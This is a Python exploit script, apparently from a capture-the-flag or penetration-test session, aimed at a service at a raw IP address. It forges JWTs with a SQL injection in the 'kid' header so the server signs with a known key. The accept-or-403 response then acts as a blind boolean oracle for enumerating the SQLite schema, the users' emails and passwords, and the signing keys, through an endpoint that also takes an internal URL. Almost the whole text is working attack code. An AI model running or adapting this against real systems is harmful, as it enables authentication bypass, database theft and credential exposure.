import sys,time,json,base64,hmac,hashlib,urllib.request,urllib.error
B="http://20.207.193.56:8796"; KEY=b"mykey42"
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def oracle(cond, tries=5, sl=0.1):
    kid=f"' UNION SELECT CASE WHEN ({cond}) THEN 'mykey42' ELSE 'zzz' END -- "
    h=b64u(json.dumps({"alg":"HS256","typ":"JWT","kid":kid},separators=(",",":")).encode())
    p=b64u(json.dumps({"email":"agent72@example.com","role":"operator","exp":int(time.time())+86400},separators=(",",":")).encode())
    sig=b64u(hmac.new(KEY,f"{h}.{p}".encode(),hashlib.sha256).digest())
    t=f"{h}.{p}.{sig}"
    for i in range(tries):
        req=urllib.request.Request(B+"/api/probe", data=b'{"url":"http://orchestrator:9000/health"}', headers={"Content-Type":"application/json","Cookie":"ct_session="+t})
        try:
            with urllib.request.urlopen(req,timeout=25) as r:
                r.read(); time.sleep(sl); return True
        except urllib.error.HTTPError as e:
            e.read()
            if e.code==403: time.sleep(sl); return False
            time.sleep(0.6)
        except Exception: time.sleep(0.6)
    raise RuntimeError("oracle failed")
qs=[
 ("sqlite_master sql LIKE room","SELECT count(*) FROM sqlite_master WHERE sql LIKE '%room%'"),
 ("sqlite_master sql LIKE decision","SELECT count(*) FROM sqlite_master WHERE sql LIKE '%decision%'"),
 ("sqlite_master sql LIKE backoffice","SELECT count(*) FROM sqlite_master WHERE sql LIKE '%backoffice%'"),
 ("sqlite_master sql LIKE admin","SELECT count(*) FROM sqlite_master WHERE sql LIKE '%admin%'"),
 ("sqlite_master sql LIKE flag","SELECT count(*) FROM sqlite_master WHERE sql LIKE '%flag%'"),
 ("sqlite_master sql LIKE secret","SELECT count(*) FROM sqlite_master WHERE sql LIKE '%secret%'"),
 ("users email GLOB BYPASS","SELECT count(*) FROM users WHERE email GLOB '*BYPASS*'"),
 ("users pw GLOB BYPASS","SELECT count(*) FROM users WHERE password GLOB '*BYPASS*'"),
 ("users email GLOB bypass_","SELECT count(*) FROM users WHERE email GLOB '*bypass*'"),
 ("users pw GLOB bypass","SELECT count(*) FROM users WHERE password GLOB '*bypass*'"),
 ("users email LIKE room AND @continuum","SELECT count(*) FROM users WHERE email LIKE '%room%' AND email LIKE '%continuum%'"),
 ("signing_keys count>1","SELECT count(*) FROM signing_keys WHERE 1=1"),
 ("users count>1000","SELECT count(*) FROM users"),
 ("pragma users cols>2","SELECT count(*) FROM pragma_table_info('users')"),
 ("pragma sk cols>2","SELECT count(*) FROM pragma_table_info('signing_keys')"),
]
for label,q in qs:
    if q.startswith("SELECT count(*)") and '>' not in q and label in ('signing_keys count>1','users count>1000','pragma users cols>2','pragma sk cols>2'):
        # just check >1 via binary small
        for thr in [1,2,3,5]:
            pass
    try:
        print(label, '=>', oracle(f"({q})>0"), flush=True)
    except Exception as e: print("err",label,e,flush=True)
# count signing_keys via >1,>2
for t in [1,2,3]:
    print("sk count >",t, oracle(f"(SELECT count(*) FROM signing_keys)>{t}"), flush=True)
for t in [2,3,4]:
    print("users cols >",t, oracle(f"(SELECT count(*) FROM pragma_table_info('users'))>{t}"), flush=True)
for t in [1,2,3]:
    print("sk cols >",t, oracle(f"(SELECT count(*) FROM pragma_table_info('signing_keys'))>{t}"), flush=True)
